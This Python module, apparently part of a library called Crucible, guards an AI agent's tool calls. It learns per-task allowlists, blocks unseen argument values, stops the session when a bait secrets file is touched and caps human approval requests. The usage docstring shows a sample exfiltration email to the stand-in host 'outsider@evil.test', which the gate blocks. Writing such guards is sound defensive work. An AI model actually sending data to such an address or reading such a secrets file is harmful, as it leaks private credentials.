"""Use Crucible on your own agent: any tools, any framework.

    rec = Recorder(constrain={"read_file": ["path"], "send_email": ["to"]})
    tools = rec.wrap({"read_file": read_file, "send_email": send_email})
    rec.task = "reply"            # trusted: comes from the user's request, never from content
    ...run your normal tasks through `tools`...
    policy = rec.learn(canaries=["secrets/api_keys.env"])

    gate = Gate(policy)
    safe = protect(real_tools, gate)
    gate.begin("reply")
    safe["send_email"](to="outsider@evil.test", body="...")      # raises Blocked

The gate decides from tool names and the values of the arguments you declare as constrained
(paths, recipients, URLs). It never inspects message bodies or any other free text.
"""
import functools
import inspect
import itertools

from .world import canon_path


class Blocked(Exception):
    def __init__(self, verdict, reason, tool, args):
        super().__init__("%s: %s (%s)" % (verdict, reason, tool))
        self.verdict, self.reason, self.tool, self.args = verdict, reason, tool, args


class SessionKilled(Blocked):
    pass


def norm(value):
    """One canonical form for a constrained value, used when learning and when checking."""
    s = str(value).strip()
    return canon_path(s) if ("/" in s or "\\" in s) else s.lower()


def learn(calls, constrain, canaries=()):
    """calls: [{"task": type, "tool": name, "args": {...}}] from LEGITIMATE runs only."""
    tasks = {}
    for c in calls:
        tools = tasks.setdefault(c["task"], {})
        spec = {a: set() for a in constrain.get(c["tool"], [])}
        entry = tools.setdefault(c["tool"], spec)
        for a in constrain.get(c["tool"], []):
            if c["args"].get(a) is not None:
                entry[a].add(norm(c["args"][a]))
    return {
        "v": 1,
        "constrain": {t: list(a) for t, a in constrain.items()},
        "canaries": sorted(norm(c) for c in canaries),
        "tasks": {t: {tool: {a: sorted(v) for a, v in args.items()} for tool, args in sorted(tools.items())}
                  for t, tools in sorted(tasks.items())},
    }


class Gate:
    def __init__(self, policy, approver=None, max_approvals=3):
        """approver(request) -> "once" | "always" | "deny": asked when a call is BLOCKED (never for
        a tripwire). Capped per session so a hijacked agent cannot flood the human with prompts."""
        self.policy = policy
        self.canaries = set(policy.get("canaries", []))
        self.task = None
        self.killed = False
        self.approver = approver
        self.max_approvals = max_approvals
        self.approvals_used = 0
        self.approvals = []

    def begin(self, task):
        """Trusted: the task type comes from the user's request, not from content."""
        self.task = task
        self.killed = False
        self.approvals_used = 0

    def decide_with_approval(self, tool, args):
        verdict, reason = self.decide(tool, args)
        constrained = self.policy.get("constrain", {}).get(tool, [])
        if (verdict != "BLOCK" or self.approver is None or self.killed
                or any(args.get(a) is None for a in constrained)):
            return verdict, reason
        if self.approvals_used >= self.max_approvals:
            return "BLOCK", "approval limit reached for this session (%d)" % self.max_approvals
        self.approvals_used += 1
        request = {"task": self.task, "tool": tool, "args": dict(args), "reason": reason}
        try:
            answer = self.approver(request)
        except Exception:                                       # a broken approver means no
            answer = "deny"
        self.approvals.append(dict(request, answer=answer))
        if answer == "once":
            return "ALLOW", "approved once by a human"
        if answer == "always":
            self._remember(tool, args)
            return "ALLOW", "approved by a human and added to the rulebook"
        return "BLOCK", "denied by a human"

    def _remember(self, tool, args):
        constrained = self.policy.get("constrain", {}).get(tool, [])
        entry = self.policy["tasks"].setdefault(self.task, {}).setdefault(tool, {a: [] for a in constrained})
        for a in constrained:
            v = norm(args[a])
            if v not in entry[a]:
                entry[a] = sorted(entry[a] + [v])

    def decide(self, tool, args):
        if self.killed:
            return "BLOCK", "session was killed by a tripwire"
        constrained = self.policy.get("constrain", {}).get(tool, [])
        values = {a: norm(args[a]) for a in constrained if args.get(a) is not None}
        for a, v in values.items():
            if v in self.canaries:
                self.killed = True
                return "TRIPWIRE", "bait value touched in %s" % a
        rules = self.policy["tasks"].get(self.task)
        if rules is None or tool not in rules:
            return "BLOCK", "tool %s is not part of task %s" % (tool, self.task)
        for a in constrained:
            if a not in values:
                return "BLOCK", "constrained argument %s is missing" % a
            if values[a] not in rules[tool][a]:
                return "BLOCK", "%s=%s was never seen for this task" % (a, values[a])
        return "ALLOW", "within the learned rulebook"

    def check(self, tool, args):
        return self.decide(tool, args)[0]


def _bind(fn, args, kwargs):
    try:
        bound = inspect.signature(fn).bind(*args, **kwargs)
        bound.apply_defaults()
        return dict(bound.arguments)
    except (TypeError, ValueError):
        return dict(kwargs)


def protect(tools, gate):
    """Wrap a {name: callable} dict so every call goes through the gate first."""
    def make(name, fn):
        @functools.wraps(fn)
        def guarded(*args, **kwargs):
            call_args = _bind(fn, args, kwargs)
            verdict, reason = gate.decide_with_approval(name, call_args)
            if verdict == "TRIPWIRE":
                raise SessionKilled(verdict, reason, name, call_args)
            if verdict != "ALLOW":
                raise Blocked(verdict, reason, name, call_args)
            return fn(*args, **kwargs)
        return guarded
    return {name: make(name, fn) for name, fn in tools.items()}


class Recorder:
    """Wrap your tools while running LEGITIMATE tasks; learn the rulebook afterwards."""

    def __init__(self, constrain):
        self.constrain = constrain
        self.task = None
        self.calls = []

    def wrap(self, tools):
        def make(name, fn):
            @functools.wraps(fn)
            def logged(*args, **kwargs):
                self.calls.append({"task": self.task, "tool": name, "args": _bind(fn, args, kwargs)})
                return fn(*args, **kwargs)
            return logged
        return {name: make(name, fn) for name, fn in tools.items()}

    def learn(self, canaries=()):
        return learn(self.calls, self.constrain, canaries)


def verify_policy(policy, limit=20000):
    """Exhaustive check of the gate's decision function over representative actions.

    The gate only tests set membership, so every value falls into one of: a learned value, a bait
    value, or any other value (one representative stands for all of them). For every task and tool
    this tries every combination of those and reports any ALLOW that breaks the rulebook, plus
    whether a tripwire really kills the session. Checks the shipped Gate code, for the tools and
    arguments the policy declares. It does not model your agent.
    """
    constrain = policy.get("constrain", {})
    tools = sorted(set(constrain) | {t for r in policy["tasks"].values() for t in r})
    known = {}
    for rules in policy["tasks"].values():
        for tool, args in rules.items():
            for a, vals in args.items():
                known.setdefault(a, set()).update(vals)
    bait = sorted(policy.get("canaries", []))
    checked, bad = 0, []
    for task, rules in policy["tasks"].items():
        for tool in tools:
            names = constrain.get(tool, [])
            pools = [sorted(known.get(a, set())) + bait + ["\x00unseen-value"] for a in names]
            for combo in itertools.islice(itertools.product(*pools), limit):
                gate = Gate(policy)
                gate.begin(task)
                args = dict(zip(names, combo))
                verdict, _ = gate.decide(tool, args)
                checked += 1
                if verdict != "ALLOW":
                    continue
                ok = tool in rules and all(norm(args[a]) in rules[tool][a] and norm(args[a]) not in bait
                                           for a in names)
                if not ok:
                    bad.append({"task": task, "tool": tool, "args": args})
        if bait:
            gate = Gate(policy)
            gate.begin(task)
            first_tool = next((t for t in tools if constrain.get(t)), None)
            if first_tool:
                gate.decide(first_tool, {constrain[first_tool][0]: bait[0]})
                for tool in tools:
                    checked += 1
                    if gate.decide(tool, {a: "x" for a in constrain.get(tool, [])})[0] != "BLOCK":
                        bad.append({"task": task, "tool": tool, "args": "after tripwire"})
    return {"proved": not bad, "actions_checked": checked, "counterexamples": bad[:5]}
